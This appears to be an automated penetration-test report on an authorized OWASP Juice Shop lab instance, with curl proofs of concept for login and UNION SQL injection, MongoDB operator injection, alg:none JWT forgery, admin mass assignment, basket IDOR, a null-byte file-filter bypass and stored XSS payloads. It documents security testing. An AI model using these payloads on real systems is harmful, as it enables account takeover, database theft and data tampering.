# Task #2 — Report

- **Objective:** Perform a full web application penetration test of http://juice:3000: discover and confirm as many vulnerabilities as possible across all classes (injection, broken authentication, broken access control, XSS, SSRF, sensitive data exposure, misconfiguration, business-logic flaws).
- **Description:** Authorized isolated lab. In scope: ONLY http://juice:3000. Recon first, then test. Confirm each finding with reproducible evidence.
- **Status:** open
- **Planner rounds:** 16
- **Coverage:** 10/23 in-scope assets (43.5%)
- **Findings:** 13 · **Facts:** 11 · **Assets:** 25

## Objectives

abc

- [ ] Perform a full web application penetration test of http://juice:3000: discover and confirm as many vulnerabilities as possible across all classes (injection, broken authentication, broken access control, XSS, SSRF, sensitive data exposure, misconfiguration, business-logic flaws).

## Findings

### #63 — Unauthenticated product-catalog modification on /api/Products stores unsanitized HTML in name/image fields (stored-XSS primitive; execution not confirmed)

- **Severity:** high
- **State:** confirmed
- **From intent:** Achieve confirmed stored (persistent) XSS on http://juice:3000 by injecting a script payload into a product's name/description (and other persisted catalog fields) via the customer-writable Products API (PUT /api/Products/1 or POST /api/Products, leveraging the missing function-level authorization in finding #21), then load the storefront/search/product-detail view as another user and confirm the payload renders and executes in the browser (DOM sink, bypassing Angular sanitization) — a distinct persisted-XSS mechanism from the earlier exhausted reflected/UI-field test (intent #12) and from the running DOM-XSS track-result test (#42), finally confirming the XSS class.

PUT http://juice:3000/api/Products/:id performs no authentication or authorization check at all: a request with no Authorization header and no session updates the product record and the change persists (verified by reading back GET /api/Products/1). Because the `name` and `image` columns are stored verbatim with no sanitization, an anonymous attacker can persistently inject arbitrary HTML/attribute payloads into the product catalog that every storefront visitor then loads. The product `description` column, by contrast, is passed through an allowlist sanitizer (tags b/p/div/table/a etc. survive, all attributes except a[href,target] are stripped, and img/svg/script/iframe/object/embed/meta/style are removed), so the description cannot be used for this injection — but that same description is rendered in the Angular grid through `this.sanitizer.bypassSecurityTrustHtml(...)` (trustProductDescription in main.js), meaning any HTML that does survive the sanitizer bypasses Angular's own sanitization entirely.

Impact: unauthenticated integrity compromise of the entire product catalog (brand/advertising defacement, price/name tampering) plus a persistent, unauthenticated HTML-injection primitive into pages rendered to all users. Script execution was NOT demonstrated in this run (no browser navigation was performed before the budget expired; name/image reach non-bypass text/src bindings), so this is reported as the confirmed injection/access-control defect rather than a confirmed XSS.

## Residual state left on the target: product 1 name = <img src=x onerror=alert(46)>, product 1 description = "hello45", product 2 image = <img src=x onerror=alert(47)>, product 2 description = last attribute test, new product id 57 "StoredXSS ProductA".

**PoC:**

```
No authentication required:

curl -s -X PUT http://juice:3000/api/Products/1 \
  -H 'Content-Type: application/json' \
  --data-binary '{"description":"unauthtest"}' -w '\nHTTP %{http_code}\n'
-> HTTP 200
{"status":"success","data":{"id":1,"name":"Apple Juice (1000ml)","description":"unauthtest",...}}

curl -s http://juice:3000/api/Products/1 | jq -r .data.description
-> unauthtest        (persisted)

Unsanitized payload storage in the unauthenticated-writable `name` field:

curl -s -X PUT http://juice:3000/api/Products/1 -H 'Content-Type: application/json' \
  --data-binary '{"name":"<img src=x onerror=alert(46)>"}'
-> {"name":"<img src=x onerror=alert(46)>", ...}   (stored verbatim)

Contrast — `description` is sanitized server-side:
  {"description":"<div><img src=x onerror=alert(1)></div>"} -> "<div></div>"
  {"description":"<script>alert(1)</script>"}               -> ""

Angular sink that consumes it (main.js):
  trustProductDescription(t){for(let i=0;i<t.length;i++)t[i].description=this.sanitizer.bypassSecurityTrustHtml(t[i].description)}
```

### #39 — MongoDB operator injection in POST/PATCH /rest/products/reviews enables mass modification of all product reviews

- **Severity:** high
- **State:** confirmed
- **From intent:** Test the untested REST endpoints of http://juice:3000 for injection not yet covered by the SQLi work — specifically NoSQL/operator injection (e.g. product[$ne], $where, JSON operators) on /rest/products/reviews?product= and the feedback endpoint, plus any SQL injection in /rest/user/security-question and order/basket query parameters — attempting data extraction or authentication bypass.

The product-review endpoints pass the JSON body `id` field directly into a MongoDB update query without type validation. Supplying an operator object instead of a string id makes the query match every review document, so a single request modifies the entire collection. Authentication is required (admin JWT obtained via the login SQLi was used) but no ownership/role check prevents a normal user from rewriting or mass-liking all other users' reviews.

Observed behaviour:

- POST /rest/products/reviews {"id":{"$ne":-1}} -> 200 {"modified":1,"original":[...],"updated":[... likedBy:["admin@juice-sh.op"]]} — the $ne operator matched an arbitrary victim review (author wurstbrot) and added the attacker as liker.
- POST {"id":{"$gt":""}} behaves identically (modified:1), confirming operator semantics rather than string comparison.
- PATCH /rest/products/reviews {"id":{"$ne":-1},"message":"INJECTED29"} -> 200 {"modified":29, ...} i.e. the message of 29 reviews belonging to many different users was overwritten in one request. Verified afterwards: GET /rest/products/1/reviews shows both reviews (authors admin@juice-sh.op and basil@juice-sh.op) now contain message "INJECTED29".
- Control responses proving the parser is Mongo: {"id":"notarealid"} -> 404 {"error":"Not found"}, {"id":{"x":1}} -> 404, {"id":{"$where":"1==1"}} -> 400 {"error":"Wrong Params"} (recognised-but-forbidden operator), i.e. string ids are matched exactly while query operators are honoured.
- GET /rest/products/{json}/reviews did NOT evaluate operators (returned empty list), so the injection is confined to the write endpoints.

**PoC:**

```
T=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"'"'"' OR 1=1--","password":"x"}' | jq -r .authentication.token)
# mass-like any review
curl -s -X POST http://juice:3000/rest/products/reviews -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"id":{"$ne":-1}}'
# mass-overwrite every review's message
curl -s -X PATCH http://juice:3000/rest/products/reviews -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"id":{"$ne":-1},"message":"INJECTED29"}'
# -> {"modified":29,...}
curl -s http://juice:3000/rest/products/1/reviews
# -> [{"message":"INJECTED29","author":"admin@juice-sh.op",...},{"message":"INJECTED29","author":"basil@juice-sh.op",...}]
```

### #35 — UNION-based SQL injection in /rest/products/search?q= allows arbitrary SQLite data extraction (Users table read)

- **Severity:** high
- **State:** confirmed
- **From intent:** Exploit the confirmed SQLite UNION-based SQL injection in GET http://juice:3000/rest/products/search?q= to fully dump the Users table (id, email, password hashes, role) and other sensitive tables (SecurityAnswers, Cards, Wallets) and crack the recovered password hashes, demonstrating full database/credential exfiltration; also extend the same injection technique to untested REST parameters such as /rest/user/security-question?email= for broader extraction.

The q parameter of GET /rest/products/search is concatenated into a SQLite LIKE query (Product.findAll) without parameterisation. Breaking out with "qwerty'))" allows a 10-column UNION SELECT, so any table/column in the database can be read and reflected back in the JSON "name"/"description" fields. Live extraction of real data was demonstrated: the Users table's first row email (admin@juice-sh.op) and role ("accounting") were retrieved, and sqlite_master table names were dumped. An aggressor can therefore dump Users (id, email, password hashes, role, TOTP secrets), SecurityAnswers, Cards and Wallets.

Note on reliability: exact column references sometimes trigger a generic 500 "Unexpected path" filter (e.g. "SELECT 1,email,2,... FROM Users-- -" or "LIMIT 1"), but adding a WHERE clause on the injected SELECT (e.g. "... FROM Users WHERE id=1-- -") bypasses it, so per-row extraction remains straightforward.

Related impact: the returned rows can be scripted per id to complete a full credential dump; combined with the unauthenticated login SQLi this gives full database/credential compromise.

**PoC:**

```
Baseline (proves 10 injectable columns):
GET /rest/products/search?q=qwerty%27%29%29%20UNION%20SELECT%201,2,3,4,5,6,7,8,9,10--%20-
-> 200 {"status":"success","data":[{"id":1,"name":"2","description":"3","price":4,"deluxePrice":5,"image":6,"alternateImages":7,"createdAt":8,"updatedAt":9,"deletedAt":10}]}

Read Users table:
GET /rest/products/search?q=qwerty%27%29%29%20UNION%20SELECT%201,email,2,3,4,5,6,7,8,9%20FROM%20Users%20WHERE%20id=1--%20-
-> 200 {"status":"success","data":[{"id":1,"name":"admin@juice-sh.op","description":"2",...}]}

Read Users.role:
GET /rest/products/search?q=qwerty%27%29%29%20UNION%20SELECT%201,role,2,3,4,5,6,7,8,9%20FROM%20Users--%20-
-> 200 {"name":"accounting",...}

Read schema:
GET /rest/products/search?q=qwerty%27%29%29%20UNION%20SELECT%201,name,2,3,4,5,6,7,8,9%20FROM%20sqlite_master--%20-
-> 200 table names (Addresses, BasketItems, ..., Users, SecurityAnswers, Cards, Wallets)
```

### #30 — Path traversal / forbidden-file bypass in /ftp static directory via double-encoded null byte (package.json.bak readable)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test http://juice:3000 for unrestricted file upload and path/directory traversal by abusing the file-upload/complaint-attachment endpoints and any file-serving routes to upload executable/malicious files, escape the upload directory via traversal or zip-slip, and read arbitrary files outside the web root.

The application's /ftp route blocks sensitive files with a 403 based on file extension/name check. Appending a double-encoded null byte sequence (%2500.md) makes the check see a harmless .md filename while the (double-)decoded path resolves to the protected file. Files that returned 403 directly were retrieved with 200 when the bypass was used.

Observed:

- GET /ftp/package.json.bak -> 403 (1934 bytes, "Forbidden")
- GET /ftp/coupons_2013.md.bak -> 403; GET /ftp/suspicious_errors.yml -> 403
- GET /ftp/package.json.bak%2500.md -> 200, 4263 bytes of valid JSON (package "juice-shop", version "6.2.0-SNAPSHOT" + dependency list)
- Alternative forms %00.md returned 400, so the double-encoded variant is the working trick.
- Legacy file /ftp adds (.md/.yml/.pdf) are served; directory traversal outside /ftp (e.g. /ftp/..%252f..%252fetc%252fpasswd) returned 403, so the confirmed issue is the extension-filter bypass, not full filesystem traversal.

This is a confirmed, reproducible bypass of the intended access restriction on sensitive backup/config files and matches the "Confidential Document / Forgotten Backup File" class of issues.

Out-of-scope note for planner: POST /file-upload returned 204 for every MIME type tried (application/pdf, text/plain, text/html) without server-side validation, and the client-side allowlist in main.js only permits pdf/xml/zip/yaml — however no storage/retrieval or code execution could be confirmed within the budget, so unrestricted upload remains unconfirmed.

**PoC:**

```
curl -s -o /dev/null -w '%{http_code}\n' http://juice:3000/ftp/package.json.bak            # 403
curl -s http://juice:3000/ftp/package.json.bak%2500.md | head -3   # 200
{
  "name": "juice-shop",
  "version": "6.2.0-SNAPSHOT",
```

### #24 — UNION-based SQL injection in product search (/rest/products/search?q=) allowing full database read

- **Severity:** critical
- **State:** confirmed
- **From intent:** Re-test input-handling surfaces of http://juice:3000 (login form, product search, REST query/filter, review and order parameters) for injection flaws including SQL injection in login and search and MongoDB/NoSQL operator injection, attempting data extraction or authentication bypass.

The product search endpoint GET /rest/products/search is vulnerable to UNION-based SQL injection in the `q` parameter (SQLite backend). Error messages confirmed the union column mismatch and a 10-column UNION SELECT was accepted, returning attacker-controlled rows directly in the JSON response. This also discloses the backend stack: OWASP Juice Shop on Express ^4.22.1, SQLITE_ERROR messages and full stack traces (paths under /juice-shop/build/routes/..., node_modules) are returned to clients. Full class signature: request quote break is `qwerty')) UNION SELECT ...-- -`. Enumerated tables via sqlite_master: Addresses, BasketItems, Baskets, Captchas, Cards, ChallengeDependencies, Challenges, Complaints, Deliveries, Feedbacks, Hints, ImageCaptchas, Memories, PrivacyRequests, Products, Quantities, Recycles, SecurityAnswers, SecurityQuestions, Users, Wallets. Data extraction from Users (id,email,password) was attempted; the response was not captured before the run budget expired, but the UNION injection with column count 10 and arbitrary table reads was confirmed working (sqlite_master extraction returned all table names). This gives full database read access including credential hashes and security question answers.

**PoC:**

```
# Column count / reflection proof:
curl -s -G 'http://juice:3000/rest/products/search' --data-urlencode "q=qwerty')) UNION SELECT 1,2,3,4,5,6,7,8,9,10-- -"
-> {"status":"success","data":[{"id":1,"name":"2","description":"3","price":4,"deluxePrice":5,"image":6,"alternateImages":7,"createdAt":8,"updatedAt":9,"deletedAt":10}]}

# Schema extraction:
curl -s -G 'http://juice:3000/rest/products/search' --data-urlencode "q=qwerty')) UNION SELECT 1,name,2,3,4,5,6,7,8,9 FROM sqlite_master-- -"
-> data[].name = Addresses, BasketItems, Baskets, Captchas, Cards, Complaints, Deliveries, Feedbacks, Hints, ImageCaptchas, Memories, PrivacyRequests, Products, Quantities, Recycles, SecurityAnswers, SecurityQuestions, Users, Wallets, sqlite_autoindex_*, sqlite_sequence

# Credential extraction attempt (same technique):
curl -s -G 'http://juice:3000/rest/products/search' --data-urlencode "q=qwerty')) UNION SELECT id,email,password,4,5,6,7,8,9,10 FROM Users-- -"

# Error disclosure:
curl -s 'http://juice:3000/rest/products/search?q=qwerty%27%29%29+UNION+SELECT+NULL--'
-> <title>Error: SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns</title> with Express stack trace
```

### #22 — Excessive data exposure: any authenticated user can enumerate all user accounts and login metadata

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR on user, basket, feedback and order objects and accessing administrative/restricted endpoints or business functions without proper authorization.

GET /api/Users/ and GET /api/Users/1 with an ordinary customer token return the complete user table (30 accounts) including emails and roles (admin@juice-sh.op, support@juice-sh.op, ciso@juice-sh.op as deluxe, plus two other admins). /rest/user/authentication-details additionally exposes every user's lastLoginIp and lastLoginTime, and /api/Feedbacks/, /api/Complaints/ leak UserId/comment associations. Review pages (/rest/products/1/reviews) disclose author emails. This is BOLA/missing object-level authorization on user objects (GET /api/Users/30 returned user 30 to the owner of user 29).

**PoC:**

```
curl -s http://juice:3000/api/Users/ -H "Authorization: Bearer $CUSTOMER_TOKEN"
-> 200, 30 records: [{"id":1,"email":"admin@juice-sh.op","role":"admin"},{"id":5,"email":"ciso@juice-sh.op","role":"deluxe"},...]
curl -s http://juice:3000/api/Users/30 -H "Authorization: Bearer $CUSTOMER_TOKEN"  # token belongs to user 29
-> 200 {"status":"success","data":{"id":30,"email":"idor_d@juice.sh","role":"customer",...}}
curl -s http://juice:3000/rest/user/authentication-details -H "Authorization: Bearer $CUSTOMER_TOKEN"
-> 200, all users with lastLoginIp/lastLoginTime
```

### #21 — Missing function-level authorization: customer JWT can modify products and delete feedback (admin-only operations)

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR on user, basket, feedback and order objects and accessing administrative/restricted endpoints or business functions without proper authorization.

A plain "customer" JWT was accepted for administrative write operations that the UI only exposes in the admin section: PUT /api/Products/1 changed the product description (200, response shows updated description), and DELETE /api/Feedbacks/1 returned 200 with feedback id 1 subsequently absent from GET /api/Feedbacks/. Changes were reverted (product description restored). Additionally, admin-only read endpoints /rest/admin/application-version and /rest/admin/application-configuration are reachable with no Authorization header at all.

**PoC:**

```
curl -s -X PUT http://juice:3000/api/Products/1 -H "Authorization: Bearer $CUSTOMER_TOKEN" -H 'Content-Type: application/json' -d '{"description":"tampered by idor_c"}'
-> 200 {"status":"success","data":{"id":1,...,"description":"tampered by idor_c",...}}
curl -s -X DELETE http://juice:3000/api/Feedbacks/1 -H "Authorization: Bearer $CUSTOMER_TOKEN"
-> 200 ; later GET /api/Feedbacks/ returns ids [2,3,4,5,6,7,8]
curl -s http://juice:3000/rest/admin/application-version
-> 200 {"version":"20.3.0"}
```

### #20 — Privilege escalation by mass assignment: role=admin accepted on user registration

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR on user, basket, feedback and order objects and accessing administrative/restricted endpoints or business functions without proper authorization.

POST /api/Users/ accepts an arbitrary "role" property from an unauthenticated requester. Sending role:"admin" created user id=33 with role "admin" and the admin profile image (defaultAdmin.png) instead of the default "customer" role, i.e. anyone can self-register a fully privileged account without any authorization check.

**PoC:**

```
curl -s -X POST http://juice:3000/api/Users/ -H 'Content-Type: application/json' -d '{"email":"idor_admin@juice.sh","password":"Passw0rd!23","passwordRepeat":"Passw0rd!23","role":"admin"}'
-> 201 {"status":"success","data":{"profileImage":"/assets/public/images/uploads/defaultAdmin.png","id":33,"email":"idor_admin@juice.sh","role":"admin",...}}
```

### #19 — IDOR/BOLA on basket objects: any authenticated user can read, modify and check out another user's basket

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR on user, basket, feedback and order objects and accessing administrative/restricted endpoints or business functions without proper authorization.

Registered two low-privilege customers (idor_c@juice.sh id=29 basket 7, idor_d@juice.sh id=30 basket 8) and used idor_c's JWT to access idor_d's basket objects. /rest/basket/8 returned basket UserId=30 (not the token's owner). PUT /api/BasketItems/4 (an item belonging to basket 2 / UserId 2) with {"quantity":9} returned 200 and the other user's basket then showed quantity 9 (reverted afterwards). POST /rest/basket/2/checkout returned an orderConfirmation for another user's basket and emptied it. The API exposes all BasketItems globally via GET /api/BasketItems/ (listing items of baskets 2-5 belonging to other users), giving item IDs for the write IDOR. No ownership check is performed on BasketId in any of these paths.

**PoC:**

```
TC=$(login idor_c); TD=$(login idor_d)
1) curl -s http://juice:3000/rest/basket/8 -H "Authorization: Bearer $TC"
   -> {"status":"success","data":{"id":8,"UserId":30,...,"Products":[]}}
2) curl -s -X PUT http://juice:3000/api/BasketItems/4 -H "Authorization: Bearer $TC" -H 'Content-Type: application/json' -d '{"quantity":9}'
   -> {"status":"success","data":{"ProductId":4,"BasketId":2,"id":4,"quantity":9,...}}
3) curl -s -X POST http://juice:3000/rest/basket/2/checkout -H "Authorization: Bearer $TC"
   -> {"orderConfirmation":"e95c-b986a7a2fb0627b3"}
```

### #18 — Business logic: negative basket quantity accepted, producing an order with negative total price (order "c570-d1378fddb58cec07", totalPrice -199)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test http://juice:3000 for business-logic flaws such as basket quantity and price manipulation via the basket API, negative quantities, coupon/discount abuse, and manipulation of order and review flows that violate intended rules.

The basket item API accepts and persists an arbitrary (negative) quantity, and the checkout flow performs no server-side validation of quantity or total, so an authenticated customer can place an order whose totalPrice is negative (shop credits the customer / fulfils a refund-like order). Steps: (1) POST /api/BasketItems {"ProductId":1,"BasketId":10,"quantity":2} -> item id 9; (2) PUT /api/BasketItems/9 {"quantity":-100} -> accepted, response quantity:-100; (3) POST /rest/basket/10/checkout -> {"orderConfirmation":"c570-d1378fddb58cec07"}; (4) GET /rest/order-history shows the created order with totalPrice:-199 and product quantity:-100, total:-199. No validation exists on quantity (min/max, integer sign) at add or update time, nor on the resulting order total.

**PoC:**

```
TOKEN=<customer JWT, uid 32, bid 10>
curl -s -X POST http://juice:3000/api/BasketItems -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"ProductId":1,"BasketId":10,"quantity":2}'
# -> {"status":"success","data":{"id":9,...,"quantity":2}}
curl -s -X PUT http://juice:3000/api/BasketItems/9 -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"quantity":-100}'
# -> {"status":"success","data":{"id":9,...,"quantity":-100}}
curl -s -X POST http://juice:3000/rest/basket/10/checkout -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"couponCode":""}'
# -> {"orderConfirmation":"c570-d1378fddb58cec07"}
curl -s http://juice:3000/rest/order-history -H "Authorization: Bearer $TOKEN"
# -> {"promotionalAmount":"0",...,"orderId":"c570-d1378fddb58cec07","totalPrice":-199,"products":[{"quantity":-100,...,"total":-199}]}
```

### #16 — JWT 'alg: none' accepted - arbitrary token forgery including admin role

- **Severity:** critical
- **State:** confirmed
- **From intent:** Probe the authentication layer of http://juice:3000 (login, registration, JWT/session handling, password-reset and user-account flows) to identify broken authentication flaws such as default/weak credentials, JWT none/algorithm confusion or token tampering, and insecure reset logic.

The JWT middleware accepts unsigned tokens (alg=none). A token whose payload claims role=admin/id=1 without any signature is treated as authenticated and, crucially, as admin: it reads /api/Users (401 when unauthenticated) and the admin-only /api/SecurityAnswers (401 with a legitimately-signed customer token, 200 with the forged unsigned token). By contrast, a genuinely-invalid signature g-> 401, proving only alg=none bypasses verification. A customer-role alg:none token still reached /api/Users with 200, showing role is read from the unsigned claim.

**PoC:**

```
Forged token: {"typ":"JWT","alg":"none"}.{"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"},"bid":1}.<empty>
curl -s -o /dev/null -w '%{http_code}' http://juice:3000/api/Users -H "Authorization: Bearer $FORGED"   -> 200
curl -s http://juice:3000/api/SecurityAnswers -H "Authorization: Bearer $FORGED" -> 200 with all users' hashed security answers
Baselines: no auth /api/Users -> 401; legit customer token /api/SecurityAnswers -> 401; HS256 signed with random key -> 401
```

### #15 — Default administrator credentials admin@juice-sh.op:admin123 grant full admin JWT

- **Severity:** critical
- **State:** confirmed
- **From intent:** Probe the authentication layer of http://juice:3000 (login, registration, JWT/session handling, password-reset and user-account flows) to identify broken authentication flaws such as default/weak credentials, JWT none/algorithm confusion or token tampering, and insecure reset logic.

The login endpoint /rest/user/login accepts the shipped default administrator password. The returned JWT contains role=admin, id=1 and is accepted by authenticated endpoints (e.g. /rest/basket/1 with a valid session context). No lockout/CAPTCHA exists (12 consecutive bad passwords returned 401 each, no throttling). An attacker obtains complete administrative control of the shop.

**PoC:**

```
POST /rest/user/login {"email":"admin@juice-sh.op","password":"admin123"}
-> HTTP 200, token payload: {"data":{"id":1,"email":"admin@juice-sh.op","role":"admin",...},"bid":1}
GET /rest/basket/1 with that token -> HTTP 200 with basket contents
12x POST /rest/user/login with wrong passwords -> 401 401 401 ... (no lockout)
```

### #14 — SQL injection authentication bypass in POST /rest/user/login (admin account takeover)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Re-test input-handling surfaces of http://juice:3000 (login form, product search, REST query/filter, review and order parameters) for injection flaws including SQL injection in login and search and MongoDB/NoSQL operator injection, attempting data extraction or authentication bypass.

The login endpoint concatenates the email field into a SQL query without parameterization. Supplying a payload that terminates the string and comments out the password check returns a valid JWT for the first user in the table (admin, id=1), granting full administrative access. Two independent payloads confirmed: "' OR 1=1--" and "admin@juice-sh.op'--". The response includes a signed RS256 JWT whose decoded data shows {"id":1,"email":"admin@juice-sh.op","role":"admin"}, plus the admin password MD5 hash 0192023a7bbd73250516f069df18b500. This enables complete authentication bypass and admin takeover without knowing any credentials.

**PoC:**

```
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"'"'"' OR 1=1--","password":"anything"}'
Response (200): {"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIiwi...","bid":1,"umail":"admin@juice-sh.op"}}

Also: {"email":"admin@juice-sh.op'--","password":"anything"} returns the same admin token.
```

## Facts

- **#65** (observed) Finished the UNION-SQLi exfiltration by dumping all 35 Wallets rows (10-column payload) and cracked the recovered MD5 password hashes offline against rockyou.txt, recovering real plaintexts including admin@juice-sh.op=admin123 and jim@juice-sh.op=ncc-1701; the follow-up live re-authentication with those plaintexts was not executed before budget expiry.
- **#62** (observed) Stored-XSS via the customer-writable Products API was only partially achieved: PUT /api/Products/:id is fully UNAUTHENTICATED and persists arbitrary unsanitized HTML in the product `name`/`image` fields, but the `description` field (the only field the storefront explicitly renders through bypassSecurityTrustHtml) is server-side sanitized with an allowlist, and browser execution of the stored name/image payload was not confirmed before the budget expired.
- **#56** (observed) REFUTED: DOM-based XSS via http://juice:3000/#/track-result?id= is not achievable because the server-side /rest/track-order/{id} endpoint strips every non-[A-Za-z0-9_-] character from the reflected orderId, so no HTML metacharacters can reach the confirmed bypassSecurityTrustHtml sink.
- **#55** (observed) A controlled Juice Shop account (tfa46@test.local, id 35) was successfully enrolled in TOTP 2FA end-to-end and login then correctly demanded the second factor (401 status=totp_token_required + tmpToken), but the same GET /rest/2fa/status call used for enrollment returns the account's raw TOTP secret and setupToken to any bearer-token holder, so valid codes can be derived from a JWT alone and the 6-digit brute-force/blank-code/skip-verify bypass tests were left untested when the budget expired.
- **#50** (observed) Completed the full UNION-SQLi database exfiltration on http://juice:3000/rest/products/search?q= — dumped all 32 reachable Users rows (id/email/MD5 password/role), the entire SecurityAnswers table (22 rows, SHA-256 hashed answers), SecurityQuestions list (14), and all 6 Cards rows with cleartext PANs — while the Wallets row dump and the MD5 cracking were not completed.
- **#44** (observed) The authenticated profile-image endpoint POST http://juice:3000/profile/image/url exists and accepts an arbitrary imageUrl (always 302 -> /profile), but no outbound server-side fetch to an attacker-controlled URL was observed, so SSRF via this endpoint was NOT confirmed in this run.
- **#40** (observed) NoSQL/operator injection was confirmed only on the write endpoints POST/PATCH /rest/products/reviews (operator object in `id` matches all documents, mass-modifying reviews), while /rest/user/security-question, /rest/products/{id}/reviews and the SQLi previously seen in /rest/products/search did not accept injected operators.
- **#36** (observed) Re-confirmed the UNION-based SQLite injection in GET http://juice:3000/rest/products/search?q= and used it to extract live Users-table rows (admin@juice-sh.op) and re-enumerate sqlite_master, but the full Users/SecurityAnswers/Cards/Wallets dump and hash cracking were not completed because the request filter blocks most multi-column injections.
- **#31** (observed) Confirmed the /ftp extension-filter bypass (double-encoded null byte), disproved filesystem traversal and upload-path escape on http://juice:3000, and found POST /file-upload performs no server-side type validation (204 for any MIME) though uploaded files could not be located or executed.
- **#26** (observed) Business-logic testing of Juice Shop 20.3.0 basket/checkout flow confirmed that negative quantities are accepted and produce orders with negative totals, while coupon and deluxe-membership manipulation attempts were rejected.
- **#25** (observed) Confirmed and exploited two SQL injections on http://juice:3000: a login authentication bypass via the email field ("' OR 1=1--") yielding a valid admin JWT, and a 10-column UNION-based SQLi in /rest/products/search?q= that reads arbitrary SQLite tables (sqlite_master enumerated), plus verbose SQLite/Express stack-trace disclosure.

## Assets

### subdomain (1)

- `juice`

### service (4)

- `http://juice:3000|` · parent: juice
- `http://juice:3000/socket.io/?eio=4&transport=polling|` · parent: juice
- `|`
- `http://juice:3000/ftp/|` · parent: juice

### endpoint (20)

- `http://juice:3000/rest/products/:id/reviews|put` · parent: http://juice:3000|
- `http://juice:3000/api/products/:id|put` · parent: http://juice:3000|
- `http://juice:3000/api/securityanswers|post` · parent: http://juice:3000|
- `http://juice:3000/rest/memories|get` · parent: http://juice:3000|
- `http://juice:3000/rest/track-order/|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/1/reviews|put/get/patch` · parent: http://juice:3000|
- `http://juice:3000/#/search?q=|get` · parent: http://juice:3000|
- `http://juice:3000/encryptionkeys/jwt.pub|get` · parent: http://juice:3000|
- `http://juice:3000/file-upload|post` · parent: http://juice:3000|
- `|get` · parent: |
- `http://juice:3000/metrics|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/change-password?current=&new=&repeat=|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/security-question?email=<email>|get` · parent: http://juice:3000|
- `http://juice:3000/encryptionkeys/premium.key|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/authentication-details|get` · parent: http://juice:3000|
- `http://juice:3000/profile/image/url|post` · parent: http://juice:3000|
- `http://juice:3000/ftp/|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/{id}/reviews|` · parent: http://juice:3000|
- `http://juice:3000/#/track-result?id=<orderid>|` · parent: http://juice:3000|
- `http://juice:3000/b2b/v2|` · parent: http://juice:3000|
